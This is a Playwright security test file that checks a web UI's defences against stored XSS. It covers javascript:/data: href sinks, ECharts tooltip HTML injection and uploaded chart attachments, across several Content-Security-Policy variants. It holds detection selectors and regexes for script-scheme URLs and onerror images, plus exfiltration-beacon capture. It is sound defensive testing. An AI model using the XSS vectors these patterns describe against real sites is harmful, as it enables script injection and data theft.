/**
 * security.e2e.ts — the browser-driven security regressions (openspec
 * add-security-invariants layer 6), lifted from audit-runner run-6's
 * preserved toolchain (store-import/mini-serve/probeB — see README.md
 * for the lineage and what the in-tree lift replaces).
 *
 * CHROMIUM-ONLY (the run-6 analysis): each regression drives the real
 * web/src tree through serve-src.mjs under the exact SHIPPED CSP
 * variant (go / nginx) AND without any CSP — proving the CODE-level
 * guards, not just the header:
 *
 *   1. href-sink stays-rejected — ingestor-controlled report.url /
 *      report.links never bind javascript:/data: URLs to anchors, and
 *      the payloads never execute (the /probe-report beacons stay
 *      silent). The run-6 finding's exact payloads.
 *   2. ECharts tooltip stored-HTML PoC — the stored widget.option
 *      tooltip.formatter (run-6's PoC) never lands as DOM: richText
 *      renderMode, no injected elements, no handlers firing.
 *   3. standing CSP assertion — the served header is BYTE-EQUAL to the
 *      SHIPPED strings (read from routes_ui.go + docker/nginx-default.
 *      conf by the server itself; drift anywhere fails here), both
 *      variants carry script-src 'self', and inline script execution is
 *      actually blocked under both.
 *   4. uploaded ECharts attachment sanitization (E1–E3) & canvas/richText
 *      image-URL refusal (E4, att-echarts-imgurl) — AttachmentChip.vue
 *      sanitizes declared vnd.echarts+json and shape-probed application/json
 *      once at parse time before theme merge, hardening HTML-only tooltips
 *      to canvas richText and refusing EVALISH and image:// / emptyimage://
 *      / { image } vectors across CSP=none, CSP=go, and CSP=nginx.
 */
import { test, expect, type Page } from '@playwright/test'
import { spawn, type ChildProcess } from 'node:child_process'
import { readFileSync, realpathSync } from 'node:fs'
import { createRequire } from 'node:module'
import path from 'node:path'
import { fileURLToPath } from 'node:url'

const here = path.dirname(fileURLToPath(import.meta.url))
const webdir = path.join(here, '..', '..')
const basePort = Number(process.env.TOR_SEC_PORT ?? 8897)
const modePort = (mode: 'go' | 'nginx' | 'none') =>
  `http://127.0.0.1:${basePort + { go: 0, nginx: 1, none: 2 }[mode]}`

// Chromium's Resource Timing buffer holds 250 entries while serve-src.mjs
// loads ~5,000 ESM modules, so performance.getEntriesByType drops echarts/core.
// Resolve the exact /nm/<realpath> URL in Node so dynamic import() inside
// page.evaluate returns the page's live singleton echarts/core module.
const webRequire = createRequire(path.join(webdir, 'package.json'))
const echartsCoreModuleUrl = '/nm' + realpathSync(webRequire.resolve('echarts/core'))

// --- the server lifecycle (one serve-src per CSP variant) -----------------------

const servers = new Map<string, ChildProcess>()

async function startServer(mode: 'go' | 'nginx' | 'none', port: number): Promise<void> {
  if (servers.has(mode)) return
  const proc = spawn(
    process.execPath,
    [path.join(here, 'serve-src.mjs'), webdir, String(port)],
    { env: { ...process.env, CSP: mode }, stdio: ['ignore', 'pipe', 'pipe'] },
  )
  servers.set(mode, proc)
  const logs: string[] = []
  proc.stdout!.on('data', (d) => logs.push(String(d)))
  proc.stderr!.on('data', (d) => logs.push(String(d)))
  const deadline = Date.now() + 20_000
  for (;;) {
    try {
      const res = await fetch(`http://127.0.0.1:${port}/__csp`)
      if (res.ok) return
    } catch {
      /* not up yet */
    }
    if (Date.now() > deadline) {
      throw new Error(`serve-src (${mode}) never became ready:\n${logs.join('')}`)
    }
    await new Promise((r) => setTimeout(r, 250))
  }
}

test.afterAll(async () => {
  for (const proc of servers.values()) proc.kill('SIGTERM')
  servers.clear()
})

// The shipped CSP strings, read from the shipped sources (the same
// drift-free source the server reads).
function shippedCSP(): { go: string; nginx: string } {
  const go = /const uiBaseCSP = ("(?:[^"\\]|\\.)*"(?:\s*\+\s*"(?:[^"\\]|\\.)*")*)/.exec(
    readFileSync(path.join(webdir, '..', 'internal', 'server', 'routes_ui.go'), 'utf8'),
  )
  const nginx = /add_header Content-Security-Policy "([^"]+)" always;/.exec(
    readFileSync(path.join(webdir, '..', 'docker', 'nginx-default.conf'), 'utf8'),
  )
  if (!go || !nginx) throw new Error('shipped CSP strings not found — the sources moved; update this read')
  return { go: JSON.parse(go[1].replace(/"\s*\+\s*"/g, '')), nginx: nginx[1] }
}

const shipped = shippedCSP()

// --- shared helpers --------------------------------------------------------------

interface RuntimeErrors {
  pageErrors: string[]
  consoleErrors: string[]
}

function watchRuntimeErrors(page: Page): RuntimeErrors {
  const errs: RuntimeErrors = { pageErrors: [], consoleErrors: [] }
  page.on('pageerror', (e) => errs.pageErrors.push(String(e)))
  page.on('console', (msg) => {
    if (msg.type() === 'error') errs.consoleErrors.push(msg.text())
  })
  return errs
}

/** open the report view and visit the Meta tab so BOTH report href-sink
 *  surfaces (the run menu's report.url entry + lazily-mounted Meta
 *  report.links) are mounted before assertions run. */
async function openReportMetaTab(
  page: Page,
  mode: 'go' | 'nginx' | 'none',
  errors: RuntimeErrors,
): Promise<void> {
  await page.goto(`${modePort(mode)}/projects/demo/testruns/run-probe/report`, { waitUntil: 'domcontentloaded' })
  // First module-graph compile through serve-src.mjs (~5,000 modules) can take
  // up to ~90 s on cold CI runners; later cells ride the warm cache.
  try {
    // the menu carries "External report" only once the report's status is
    // read: the wait is for the entry itself, so the sink is really there
    await page.locator('[data-testid="report-menu"]').click({ timeout: 90_000 })
    await expect(page.locator('[data-testid="menu-reporturl"]')).toBeVisible({ timeout: 90_000 })
    await page.keyboard.press('Escape')
    await expect(page.locator('[data-testid="menu-reporturl"]')).toHaveCount(0)
  } catch (err) {
    throw new Error(
      `${String(err)}\nconsoleErrors=${JSON.stringify(errors.consoleErrors)}\npageErrors=${JSON.stringify(errors.pageErrors)}`,
      { cause: err },
    )
  }
  const metaTab = page.locator('[data-testid="pane-tab-meta"]')
  await expect(metaTab).toBeVisible()
  await metaTab.click()
  await expect(page.locator('[data-testid="run-meta-links"]')).toBeVisible()
}

/** open the dashboard board and wait for both stored-widget canvases to mount */
async function openDashboard(
  page: Page,
  mode: 'go' | 'nginx' | 'none',
  errors: RuntimeErrors,
): Promise<void> {
  await page.goto(`${modePort(mode)}/projects/demo/dashboards/dash-probe`, { waitUntil: 'domcontentloaded' })
  try {
    for (const id of ['w-hostile', 'w-hostile-html']) {
      const widget = page.locator(`[data-testid="widget-${id}"]`)
      await expect(widget).toBeVisible({ timeout: 90_000 })
      await expect(widget.locator('canvas').first()).toBeVisible({ timeout: 30_000 })
    }
  } catch (err) {
    throw new Error(
      `${String(err)}\nconsoleErrors=${JSON.stringify(errors.consoleErrors)}\npageErrors=${JSON.stringify(errors.pageErrors)}`,
      { cause: err },
    )
  }
}

interface TooltipProbe {
  foundInstance: boolean
  renderMode: string | null
  confine: boolean | null
  tspans: string[]
  htmlTooltipActive: boolean
}

async function inspectWidgetTooltip(page: Page, widgetId: string): Promise<TooltipProbe> {
  return page.evaluate(
    async ({ id, echartsUrl }) => {
      const widgetEl = document.querySelector(`[data-testid="widget-${id}"]`)
      if (!widgetEl) {
        return { foundInstance: false, renderMode: null, confine: null, tspans: [], htmlTooltipActive: false }
      }
      const echarts = (await import(echartsUrl)) as {
        getInstanceByDom: (el: Element) =>
          | {
              getOption: () => {
                tooltip?:
                  | Array<{ renderMode?: string; confine?: boolean }>
                  | { renderMode?: string; confine?: boolean }
              }
              getZr: () => {
                storage: {
                  getDisplayList: (update?: boolean) => Array<{
                    type?: string
                    z?: number
                    invisible?: boolean
                    ignore?: boolean
                    parent?: { invisible?: boolean; ignore?: boolean } | null
                    style?: { text?: string }
                  }>
                }
              }
            }
          | undefined
      }
      let inst: ReturnType<typeof echarts.getInstanceByDom> | undefined
      const canvas = widgetEl.querySelector('canvas')
      for (let el: Element | null = canvas; el && el !== widgetEl.parentElement; el = el.parentElement) {
        inst = echarts.getInstanceByDom(el)
        if (inst) break
      }
      if (!inst) {
        const host = widgetEl.querySelector('[_echarts_instance_]')
        if (host) inst = echarts.getInstanceByDom(host)
      }
      if (!inst) {
        return { foundInstance: false, renderMode: null, confine: null, tspans: [], htmlTooltipActive: false }
      }
      const opt = inst.getOption()
      const tip = Array.isArray(opt.tooltip) ? opt.tooltip[0] : opt.tooltip
      const renderMode = typeof tip?.renderMode === 'string' ? tip.renderMode : null
      const confine = typeof tip?.confine === 'boolean' ? tip.confine : null

      const displayList = inst.getZr().storage.getDisplayList(true)
      const tspans = displayList
        .filter(
          (el) =>
            el.type === 'tspan' &&
            !el.invisible &&
            !el.ignore &&
            !el.parent?.invisible &&
            !el.parent?.ignore &&
            (el.z ?? 0) >= 60,
        )
        .map((el) => String(el.style?.text ?? '').trim())
        .filter((s) => s.length > 0)

      const htmlTooltipActive =
        widgetEl.querySelector('#tooltipPayloadLink, #tooltipHtmlImg, img[src="x"]') !== null ||
        Array.from(widgetEl.querySelectorAll('div')).some(
          (d) =>
            d.style.pointerEvents === 'none' &&
            d.style.display !== 'none' &&
            d.style.visibility !== 'hidden' &&
            (d.innerHTML.includes('<img') ||
              d.innerHTML.includes('<a ') ||
              (d.textContent ?? '').trim().length > 0),
        )

      return { foundInstance: true, renderMode, confine, tspans, htmlTooltipActive }
    },
    { id: widgetId, echartsUrl: echartsCoreModuleUrl },
  )
}

async function hoverDonutForTooltip(page: Page, widgetId: string): Promise<TooltipProbe> {
  const widget = page.locator(`[data-testid="widget-${widgetId}"]`)
  const canvas = widget.locator('canvas').first()
  await canvas.scrollIntoViewIfNeeded()
  const box = await canvas.boundingBox()
  expect(box, `widget ${widgetId} canvas must have a rendered bounding box`).not.toBeNull()

  // pieOption plots the donut at center [50%, 44%] with radius [45%, 72%] of
  // min(width, height) / 2 — target the mid-ring at four cardinal points.
  const cx = box!.x + box!.width * 0.5
  const cy = box!.y + box!.height * 0.44
  const rMid = (Math.min(box!.width, box!.height) / 2) * 0.585
  const ringPoints: [number, number][] = [
    [cx + rMid, cy],
    [cx - rMid, cy],
    [cx, cy - rMid],
    [cx, cy + rMid],
  ]

  // ECharts runs a 600 ms pie draw animation (MOTION.draw): a single hover the
  // instant <canvas> appears can land mid-animation with empty TSpans. Sweep
  // across the donut ring until a canvas tooltip (or HTML tooltip on mutant)
  // renders, bounded at 4 s.
  let probe: TooltipProbe = {
    foundInstance: false,
    renderMode: null,
    confine: null,
    tspans: [],
    htmlTooltipActive: false,
  }
  const deadline = Date.now() + 4_000
  let step = 0
  while (Date.now() < deadline) {
    const [px, py] = ringPoints[step % ringPoints.length]
    step++
    await page.mouse.move(px, py, { steps: 4 })
    // Bounded settle margin (test-strategy): let ECharts process the hover and
    // advance through its 600 ms pie draw animation between ring samples.
    await page.waitForTimeout(200)
    probe = await inspectWidgetTooltip(page, widgetId)
    if (probe.tspans.length > 0 || probe.htmlTooltipActive) break
  }
  if (probe.htmlTooltipActive) {
    // Bounded settle margin (test-strategy): allow an injected img onerror
    // handler (if a sanitizer regressed) to fire __probeMark before reading.
    await page.waitForTimeout(250)
  }
  return probe
}

/** the observation beacons the payloads would fire — must stay silent */
async function probeBeaconFired(page: Page, kinds: string[]): Promise<string[]> {
  return page.evaluate(async (want) => {
    // probe-init posts beacons to /probe-report; the test process cannot
    // read the server log, so the page itself tracks what WOULD have run:
    // any executed javascript: URL flips a window flag before posting.
    const fired: string[] = []
    for (const k of want) {
      // eslint-disable-next-line @typescript-eslint/no-explicit-any
      if ((window as any).__probeFired?.[k]) fired.push(k)
    }
    return fired
  }, kinds)
}

interface BeaconLog {
  sameOrigin: string[]
  crossOrigin: string[]
  websockets: string[]
}

interface FetchExfilLog {
  sameOrigin: string[]
  crossOrigin: string[]
}

const ALLOWED_PUBLIC_IMAGES = new Set(['/logo.svg', '/logo_mono.svg', '/favicon.svg'])

function isAllowedShellRequest(url: string, resourceType: string, baseOrigin: string): boolean {
  try {
    const parsed = new URL(url)
    if (parsed.origin !== baseOrigin) return false
    const p = parsed.pathname
    if (resourceType === 'document') {
      return (
        p === '/' ||
        p === '/index.html' ||
        p.startsWith('/projects/') ||
        p.startsWith('/login') ||
        p.startsWith('/settings') ||
        p.startsWith('/storage') ||
        p.startsWith('/spaces')
      )
    }
    if (resourceType === 'script') {
      return p === '/env.js' || p === '/probe-init.js' || p.startsWith('/src/') || p.startsWith('/nm/')
    }
    if (resourceType === 'image') {
      return ALLOWED_PUBLIC_IMAGES.has(p)
    }
    return false
  } catch {
    return false
  }
}

function recordRouteDestination(log: BeaconLog, url: string, baseOrigin: string): void {
  try {
    const parsed = new URL(url)
    if (parsed.origin === baseOrigin) log.sameOrigin.push(url)
    else log.crossOrigin.push(url)
  } catch {
    log.crossOrigin.push(url)
  }
}

/**
 * Capture every non-shell HTTP request, nested beacon, and WebSocket attempt
 * (openspec fix-test-mechanics-batch-5, Item 2).
 *
 * Playwright dispatches `page.route` handlers LIFO (`_routes.unshift`):
 *   1. Register catch-all `**\/*` FIRST so non-shell HTTP (arbitrary paths/hosts,
 *      `navigator.sendBeacon`, CSS `background-image`, `<link rel="prefetch">`)
 *      is fulfilled and classified by destination (`sameOrigin` vs `crossOrigin`),
 *      while only the measured shell/asset allowlist continues to `serve-src.mjs`.
 *   2. Register widened `**\/__beacon**` SECOND so nested beacons preempt even
 *      allowlisted prefixes rather than becoming shadowed dead code.
 *   3. Attach `page.on('websocket', ...)` (NOT `page.routeWebSocket`, which
 *      monkey-patches `window.WebSocket` before Blink's CSP check and suppresses
 *      `connect-src` CSP errors under `CSP=go` and `CSP=nginx`).
 *
 * Speculative hints (`<link rel="preconnect">`, `<link rel="dns-prefetch">`)
 * execute outside Blink's Fetch/CSP pipeline and Playwright's listeners and are
 * documented as out of harness reach in `web/tests/security/README.md`.
 */
async function watchBeacons(page: Page, baseOrigin: string): Promise<BeaconLog> {
  const log: BeaconLog = { sameOrigin: [], crossOrigin: [], websockets: [] }
  page.on('websocket', (ws) => {
    log.websockets.push(ws.url())
  })
  // 1. Catch-all registered FIRST (LIFO base fallback).
  await page.route('**/*', async (route) => {
    const req = route.request()
    const u = req.url()
    if (isAllowedShellRequest(u, req.resourceType(), baseOrigin)) {
      await route.continue()
      return
    }
    recordRouteDestination(log, u, baseOrigin)
    await route.fulfill({ status: 200, contentType: 'text/plain', body: 'ok' })
  })
  // 2. Widened beacon glob registered SECOND (LIFO preemption over catch-all).
  await page.route('**/__beacon**', async (route) => {
    recordRouteDestination(log, route.request().url(), baseOrigin)
    await route.fulfill({ status: 200, contentType: 'text/plain', body: 'ok' })
  })
  return log
}

/**
 * Inspect `window.__probeCalls` populated by `probe-init.js`'s patched
 * `window.fetch` (which intercepts before the browser network layer and Blink
 * CSP) and return every call outside the measured mock API allowlist.
 * Malformed/unparseable entries fail closed and are classified as `crossOrigin`.
 */
async function readUnexpectedFetchCalls(page: Page, baseOrigin: string): Promise<FetchExfilLog> {
  const calls = await page.evaluate(() => {
    // eslint-disable-next-line @typescript-eslint/no-explicit-any
    const raw = (window as any).__probeCalls
    return Array.isArray(raw) ? raw.map((x: unknown) => String(x)) : []
  })
  const unexpected: FetchExfilLog = { sameOrigin: [], crossOrigin: [] }
  for (const entry of calls) {
    try {
      const parsed = new URL(entry)
      const isMockApi =
        parsed.origin === baseOrigin &&
        (parsed.pathname.startsWith('/api/v1/') || parsed.pathname.startsWith('/testruns/run-probe/'))
      if (isMockApi) continue
      if (parsed.origin === baseOrigin) unexpected.sameOrigin.push(entry)
      else unexpected.crossOrigin.push(entry)
    } catch {
      // Fail closed on malformed/unparseable URLs from probe-init.js fallback.
      unexpected.crossOrigin.push(entry)
    }
  }
  return unexpected
}

// --- 1. the href-sink stays-rejected regression ----------------------------------

for (const mode of ['go', 'nginx', 'none'] as const) {
  test(`href-sink stays-rejected under CSP=${mode} (run-6 payload)`, async ({ page }) => {
    const errors = watchRuntimeErrors(page)
    await startServer(mode, basePort + { go: 0, nginx: 1, none: 2 }[mode])
    const beacons = await watchBeacons(page, modePort(mode))
    await openReportMetaTab(page, mode, errors)

    // Surface 1 (report.url): the run menu's "External report" entry MUST be
    // mounted, disabled and no anchor (proving safeHref rejected report.url
    // rather than hiding the control).
    await page.locator('[data-testid="report-menu"]').click()
    const entry = page.locator('[data-testid="menu-reporturl"]')
    await expect(entry).toBeVisible()
    const extEntry = await entry.evaluate((el) => ({
      tag: el.tagName,
      href: el.getAttribute('href'),
      disabled: el.hasAttribute('disabled'),
    }))
    expect.soft(extEntry.tag, 'report.url javascript: payload must render as non-anchor').not.toBe('A')
    expect.soft(extEntry.href, 'the external-report entry must carry no href').toBeNull()
    expect.soft(extEntry.disabled, 'the entry for an unsafe address is disabled').toBe(true)
    await page.keyboard.press('Escape')

    // Surface 2 (report.links on the Meta tab): payload-link and data-link
    // render as inert non-anchor text while the legitimate https: control link
    // stays a visible anchor (proving safeHref rejects without over-blocking).
    const okLink = page.locator('[data-testid="run-meta-links"] a[href="https://example.test/report"]')
    await expect.soft(okLink, 'legitimate https: link must render visible').toBeVisible()
    await expect.soft(okLink).toContainText('ok-link')

    const inertTexts = await page.locator('[data-testid="run-meta-links"]').evaluate((root) =>
      Array.from(root.querySelectorAll('span.inert'))
        .filter((el) => !el.closest('a'))
        .map((el) => (el.textContent ?? '').trim()),
    )
    expect
      .soft(inertTexts, 'payload-link and data-link must render as inert text under run-meta-links')
      .toEqual(expect.arrayContaining(['payload-link', 'data-link']))

    // THE stays-rejected assertion: no anchor anywhere carries a
    // javascript:/data:/vbscript: href (safeHref renders them as inert text).
    const badAnchors = await page.evaluate(() =>
      Array.from(document.querySelectorAll('a'))
        .filter((a) => {
          const norm = (a.getAttribute('href') ?? '').replace(/[\t\n\r]+/g, '').trim()
          return /^(?:javascript|data|vbscript):/i.test(norm)
        })
        .map((a) => ({ href: a.getAttribute('href'), text: (a.textContent ?? '').trim().slice(0, 40) })),
    )

    // The click leg (review fix 9; scrolled via locator so anchors below the
    // 900 px viewport such as payload-link / data-link are exercised on mutant):
    // any payload-bearing anchor that slipped past the guard gets clicked —
    // popups are captured and beacons must stay silent.
    const popups: string[] = []
    page.on('popup', (p2) => {
      popups.push(p2.url())
      void p2.close().catch(() => undefined)
    })
    const slipped = page.locator(
      'a[href^="javascript:" i], a[href^="data:" i], a[href^="vbscript:" i]',
    )
    const slippedCount = await slipped.count()
    for (let i = 0; i < slippedCount; i++) {
      const a = slipped.nth(i)
      await a.scrollIntoViewIfNeeded()
      await a.click({ timeout: 5_000 })
      // Bounded settle margin (test-strategy): let popup/beacon dispatch settle.
      await page.waitForTimeout(300)
    }

    expect.soft(badAnchors, 'no javascript:/data:/vbscript: href may bind to an anchor sink').toEqual([])
    expect.soft(popups, 'no payload navigation may open').toEqual([])
    const fired = await probeBeaconFired(page, ['js-url-ran', 'js-link-ran'])
    expect.soft(fired, 'no payload beacon may fire').toEqual([])
    const fetchCalls = await readUnexpectedFetchCalls(page, modePort(mode))
    expect.soft(beacons.sameOrigin, 'zero same-origin HTTP beacons on report route').toEqual([])
    expect.soft(beacons.crossOrigin, 'zero cross-origin HTTP beacons on report route').toEqual([])
    expect.soft(beacons.websockets, 'zero WebSocket connections on report route').toEqual([])
    expect.soft(fetchCalls.sameOrigin, 'zero unexpected same-origin fetch calls on report route').toEqual([])
    expect.soft(fetchCalls.crossOrigin, 'zero unexpected cross-origin fetch calls on report route').toEqual([])
    expect.soft(errors.pageErrors, 'zero uncaught pageerrors on report route').toEqual([])
    expect.soft(errors.consoleErrors, 'zero console errors on report route').toEqual([])
  })
}

// --- 2. the ECharts tooltip stored-HTML PoC regression ---------------------------

for (const mode of ['none', 'go'] as const) {
  test(`stored widget tooltip.formatter renders richText under CSP=${mode} (run-6 PoC)`, async ({ page }) => {
    const errors = watchRuntimeErrors(page)
    await startServer(mode, basePort + { go: 0, nginx: 1, none: 2 }[mode])
    const beacons = await watchBeacons(page, modePort(mode))
    await openDashboard(page, mode, errors)

    // Exercise BOTH sanitizer legs on live canvas richText tooltips:
    //   1. w-hostile: run-6 javascript: + HTML formatter + renderMode:'html' ->
    //      walk() throws OptionUnsafeError -> fallback to safe pieTooltip.
    //   2. w-hostile-html: HTML-only formatter (no EVALISH keywords) +
    //      renderMode:'html' -> walk() accepts -> hardenTooltip() forces
    //      renderMode:'richText' + confine:true -> literal string on canvas.
    for (const widgetId of ['w-hostile', 'w-hostile-html'] as const) {
      const probe = await hoverDonutForTooltip(page, widgetId)

      expect.soft(probe.foundInstance, `${widgetId}: live ECharts instance must be found`).toBe(true)
      expect.soft(probe.renderMode, `${widgetId}: tooltip.renderMode must be richText`).toBe('richText')
      expect.soft(probe.confine, `${widgetId}: tooltip.confine must be true`).toBe(true)
      expect
        .soft(probe.tspans.length, `${widgetId}: visible ZRender TSpan tooltip text must render on canvas`)
        .toBeGreaterThan(0)

      const tooltipText = probe.tspans.join(' ')
      if (widgetId === 'w-hostile') {
        expect.soft(tooltipText, 'w-hostile must render safe pie slice tooltip text').toMatch(/\b(passed|failed)\b/i)
        expect.soft(tooltipText, 'w-hostile richText tooltip must carry no injected <img> markup').not.toContain('<img')
        expect.soft(tooltipText, 'w-hostile richText tooltip must carry no injected <a> markup').not.toContain('<a ')
      } else {
        expect
          .soft(tooltipText, 'w-hostile-html must draw the literal formatter string inertly on canvas')
          .toContain('<img')
        expect.soft(tooltipText).toContain('tooltipHtmlImg')
      }

      // THE PoC DOM-injection assertions while the tooltip is active:
      // injected markup must never land in DOM.
      const injected = await page.evaluate(() => ({
        payloadElements: document.querySelectorAll('#tooltipPayloadLink, #tooltipHtmlImg, img[src="x"]').length,
        anyScriptyTooltip: Array.from(document.querySelectorAll('div')).some(
          (d) =>
            (d.className.includes('tooltip') || d.style.pointerEvents === 'none') &&
            d.querySelector('img[onerror], a[href^="javascript:"]') !== null,
        ),
      }))
      expect.soft(injected.payloadElements, `${widgetId}: PoC markup elements must not exist in DOM`).toBe(0)
      expect.soft(injected.anyScriptyTooltip, `${widgetId}: no HTML tooltip DOM may carry injected elements`).toBe(false)
    }

    const fired = await probeBeaconFired(page, ['tooltip-img-ran', 'tooltip-link-ran', 'tooltip-html-img-ran'])
    expect.soft(fired, 'no tooltip payload beacon may fire').toEqual([])
    const fetchCalls = await readUnexpectedFetchCalls(page, modePort(mode))
    expect.soft(beacons.sameOrigin, 'zero same-origin HTTP beacons on dashboard route').toEqual([])
    expect.soft(beacons.crossOrigin, 'zero cross-origin HTTP beacons on dashboard route').toEqual([])
    expect.soft(beacons.websockets, 'zero WebSocket connections on dashboard route').toEqual([])
    expect.soft(fetchCalls.sameOrigin, 'zero unexpected same-origin fetch calls on dashboard route').toEqual([])
    expect.soft(fetchCalls.crossOrigin, 'zero unexpected cross-origin fetch calls on dashboard route').toEqual([])
    expect.soft(errors.pageErrors, 'zero uncaught pageerrors on dashboard route').toEqual([])
    expect.soft(errors.consoleErrors, 'zero console errors (including CSP violations) on dashboard route').toEqual([])
  })
}

// --- 3. the standing CSP assertion -----------------------------------------------

// Coverage note (review fix 9): these pin the two SHIPPED STATIC
// variants (the go shell + the docker nginx header). The analytics-
// CONFIGURED variant (uiCSPWith, script-src/connect-src widened by
// a configured provider) is pinned Go-side by it_security_usercontent_test.go's
// uiCSP("'self'", "'self'") == uiBaseCSP equality test, which renders
// through the identical uiCSPWith call; the browser harness deliberately
// does not need an analytics fixture.
for (const mode of ['go', 'nginx'] as const) {
  test(`standing CSP: served header is byte-equal to the shipped ${mode} policy, script-src 'self'`, async ({
    request,
  }) => {
    await startServer(mode, basePort + { go: 0, nginx: 1, none: 2 }[mode])
    const res = await request.get(modePort(mode) + '/')
    const served = res.headers()['content-security-policy']
    expect(served, `the ${mode} variant must carry the exact shipped policy`).toBe(shipped[mode])
    expect(served, "both shipped variants keep script-src 'self'").toContain("script-src 'self'")
    expect(served, 'no inline carve-out may creep in').not.toContain('unsafe-eval')
    // The server's own drift-free read agrees (serve-src reads the same
    // shipped sources; a mismatch means the server serves something
    // other than what it parsed).
    const meta = await (await request.get(modePort(mode) + '/__csp')).json()
    expect(meta.served).toBe(served)
    expect(meta.shipped[mode]).toBe(shipped[mode])
  })
}

test('standing CSP: inline script execution is actually blocked under the shipped policy', async ({ page }) => {
  await startServer('go', basePort)
  await page.goto(modePort('go') + '/', { waitUntil: 'domcontentloaded' })
  const inlineRan = await page.evaluate(
    () =>
      new Promise<boolean>((resolve) => {
        // eslint-disable-next-line @typescript-eslint/no-explicit-any
        (window as any).__inlineCanary = false
        const s = document.createElement('script')
        s.textContent = 'window.__inlineCanary = true'
        document.head.appendChild(s)
        setTimeout(() => resolve(Boolean((window as unknown as Record<string, boolean>).__inlineCanary)), 300)
      }),
  )
  expect(inlineRan, 'script-src self must block inline script execution').toBe(false)
})

// --- 4 & 5. uploaded ECharts attachment regressions (E1–E4) ----------------------

async function openFailAttachmentsTab(
  page: Page,
  mode: 'go' | 'nginx' | 'none',
  errors: RuntimeErrors,
): Promise<void> {
  await page.goto(`${modePort(mode)}/projects/demo/testruns/run-probe/report#r-fail`, {
    waitUntil: 'domcontentloaded',
  })
  try {
    await expect(page.locator('[data-testid="composed-result-detail"]')).toBeVisible({ timeout: 90_000 })
    await page.locator('[data-testid="detail-tab-attachments"]').click()
    await expect(page.locator('[data-testid="composed-attachments"]')).toBeVisible({ timeout: 30_000 })
  } catch (err) {
    throw new Error(
      `${String(err)}\nconsoleErrors=${JSON.stringify(errors.consoleErrors)}\npageErrors=${JSON.stringify(errors.pageErrors)}`,
      { cause: err },
    )
  }
}

interface AttachmentTooltipProbe extends TooltipProbe {
  seriesTooltipModes: Array<{ renderMode: string | null; confine: boolean | null }>
}

async function inspectAttachmentTooltip(page: Page, attId: string): Promise<AttachmentTooltipProbe> {
  return page.evaluate(
    async ({ id, echartsUrl }) => {
      const hostEl = document.querySelector(`[data-att-id="${id}"] [data-testid="att-preview-echarts"]`)
      if (!hostEl) {
        return {
          foundInstance: false,
          renderMode: null,
          confine: null,
          seriesTooltipModes: [],
          tspans: [],
          htmlTooltipActive: false,
        }
      }
      const echarts = (await import(echartsUrl)) as {
        getInstanceByDom: (el: Element) =>
          | {
              getOption: () => {
                tooltip?:
                  | Array<{ renderMode?: string; confine?: boolean }>
                  | { renderMode?: string; confine?: boolean }
                series?: Array<{
                  tooltip?: { renderMode?: string; confine?: boolean }
                }>
              }
              getZr: () => {
                storage: {
                  getDisplayList: (update?: boolean) => Array<{
                    type?: string
                    z?: number
                    invisible?: boolean
                    ignore?: boolean
                    parent?: { invisible?: boolean; ignore?: boolean } | null
                    style?: { text?: string }
                  }>
                }
              }
            }
          | undefined
      }
      let inst: ReturnType<typeof echarts.getInstanceByDom> | undefined
      const canvas = hostEl.querySelector('canvas')
      for (let el: Element | null = canvas; el && el !== hostEl.parentElement; el = el.parentElement) {
        inst = echarts.getInstanceByDom(el)
        if (inst) break
      }
      if (!inst) {
        const ecHost = hostEl.querySelector('[_echarts_instance_]')
        if (ecHost) inst = echarts.getInstanceByDom(ecHost)
      }
      if (!inst) {
        return {
          foundInstance: false,
          renderMode: null,
          confine: null,
          seriesTooltipModes: [],
          tspans: [],
          htmlTooltipActive: false,
        }
      }
      const opt = inst.getOption()
      const tip = Array.isArray(opt.tooltip) ? opt.tooltip[0] : opt.tooltip
      const renderMode = typeof tip?.renderMode === 'string' ? tip.renderMode : null
      const confine = typeof tip?.confine === 'boolean' ? tip.confine : null
      const seriesTooltipModes = (opt.series ?? [])
        .filter((s) => s.tooltip && typeof s.tooltip === 'object')
        .map((s) => ({
          renderMode: typeof s.tooltip?.renderMode === 'string' ? s.tooltip.renderMode : null,
          confine: typeof s.tooltip?.confine === 'boolean' ? s.tooltip.confine : null,
        }))

      const displayList = inst.getZr().storage.getDisplayList(true)
      const tspans = displayList
        .filter(
          (el) =>
            el.type === 'tspan' &&
            !el.invisible &&
            !el.ignore &&
            !el.parent?.invisible &&
            !el.parent?.ignore &&
            (el.z ?? 0) >= 60,
        )
        .map((el) => String(el.style?.text ?? '').trim())
        .filter((s) => s.length > 0)

      const htmlTooltipActive =
        hostEl.querySelector(
          '#attRun6Img, #attRun6Link, #attHtmlSameBeacon, #attHtmlCrossBeacon, #attHtmlImg, #attSeriesSameBeacon, #attSeriesCrossBeacon, #attSeriesImg, #attShapeBeacon, #attShapeImg, #attShapeEvalImg, img[src="x"]',
        ) !== null ||
        Array.from(hostEl.querySelectorAll('div')).some(
          (d) =>
            d.style.pointerEvents === 'none' &&
            d.style.display !== 'none' &&
            d.style.visibility !== 'hidden' &&
            (d.innerHTML.includes('<img') ||
              d.innerHTML.includes('<a ') ||
              (d.textContent ?? '').trim().length > 0),
        )

      return { foundInstance: true, renderMode, confine, seriesTooltipModes, tspans, htmlTooltipActive }
    },
    { id: attId, echartsUrl: echartsCoreModuleUrl },
  )
}

async function hoverAttachmentCanvas(page: Page, attId: string): Promise<AttachmentTooltipProbe> {
  const preview = page.locator(`[data-att-id="${attId}"] [data-testid="att-preview-echarts"]`)
  const canvas = preview.locator('canvas').first()
  await canvas.scrollIntoViewIfNeeded()
  const box = await canvas.boundingBox()
  expect(box, `${attId}: chart canvas must have a rendered bounding box`).not.toBeNull()
  expect(box!.width, `${attId}: chart canvas width must be non-zero`).toBeGreaterThan(0)
  expect(box!.height, `${attId}: chart canvas height must be non-zero`).toBeGreaterThan(0)

  const sampleFractions: [number, number][] = [
    [0.5, 0.5],
    [0.45, 0.45],
    [0.55, 0.5],
    [0.35, 0.55],
    [0.65, 0.55],
    [0.35, 0.7],
    [0.65, 0.7],
  ]

  let probe: AttachmentTooltipProbe = {
    foundInstance: false,
    renderMode: null,
    confine: null,
    seriesTooltipModes: [],
    tspans: [],
    htmlTooltipActive: false,
  }
  const deadline = Date.now() + 4_000
  let step = 0
  while (Date.now() < deadline) {
    const [fx, fy] = sampleFractions[step % sampleFractions.length]
    step++
    await page.mouse.move(box!.x + box!.width * fx, box!.y + box!.height * fy, { steps: 4 })
    // Bounded settle margin (test-strategy): let ECharts process hover across draw animation.
    await page.waitForTimeout(200)
    probe = await inspectAttachmentTooltip(page, attId)
    if (probe.tspans.length > 0 || probe.htmlTooltipActive) break
  }
